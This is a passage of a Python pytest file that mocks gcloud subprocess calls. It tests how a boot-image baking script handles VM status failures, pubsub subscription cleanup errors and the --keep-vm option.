                "status": "RUNNING" if failure == "running" else "TERMINATED",
            }
            return subprocess.CompletedProcess(args, 0, json.dumps(vm))
        if "get-guest-attributes" in cmd:
            status = {"missing": "", "failed": "failed"}.get(failure, "ok")
            return subprocess.CompletedProcess(args, 0, status)
        return _vm_result(args)

    monkeypatch.setattr(module.subprocess, "run", gcloud)
    waiter = module.release_report_wait
    if failure == "refused":
        stream: Future[None] = Future()
        stream.set_exception(PermissionError("denied"))
        monkeypatch.setattr(waiter, "_subscribe", lambda _: lambda sub, cb: stream)
    if failure == "timeout":
        monkeypatch.setattr(waiter, "wait_for_report", lambda *args: (None, ""))
    with pytest.raises((SystemExit, subprocess.CalledProcessError), match=message):
        module.main()
    assert sum("describe" in cmd for cmd in calls) == describes
    assert not any("images" in cmd and "create" in cmd for cmd in calls)
    assert not any("instances" in cmd and "delete" in cmd for cmd in calls)
    created, deleted = [cmd for cmd in calls if cmd[0] == "pubsub"]
    assert deleted == ["pubsub", "subscriptions", "delete", created[3]]


def test_keep_vm_still_cleans_each_subscription_and_warns_on_failure(
    monkeypatch, capsys
):
    """A subscription delete failure names the orphan and preserves publication."""
    module = _load(monkeypatch)
    _bake_args(monkeypatch, "--keep-vm")
    deleted = []

    def gcloud(args, **kwargs):
        """Fail cleanup of each distinct queue after a successful bake."""
        if "delete" in args:
            assert "subscriptions" in args
            deleted.append(args[-1])
            raise subprocess.CalledProcessError(1, args, stderr="delete denied")
        if "get-guest-attributes" in args:
            return subprocess.CompletedProcess(args, 0, "ok")
        return _vm_result(args)

    monkeypatch.setattr(module.subprocess, "run", gcloud)
    assert module.main() == 0
    assert module.main() == 0
    assert len(set(deleted)) == 2
    out, err = capsys.readouterr()
    assert out.count("boot image: projects/p/global/images/") == 2
    for name in deleted:
        assert name in err
    assert "delete denied" in err
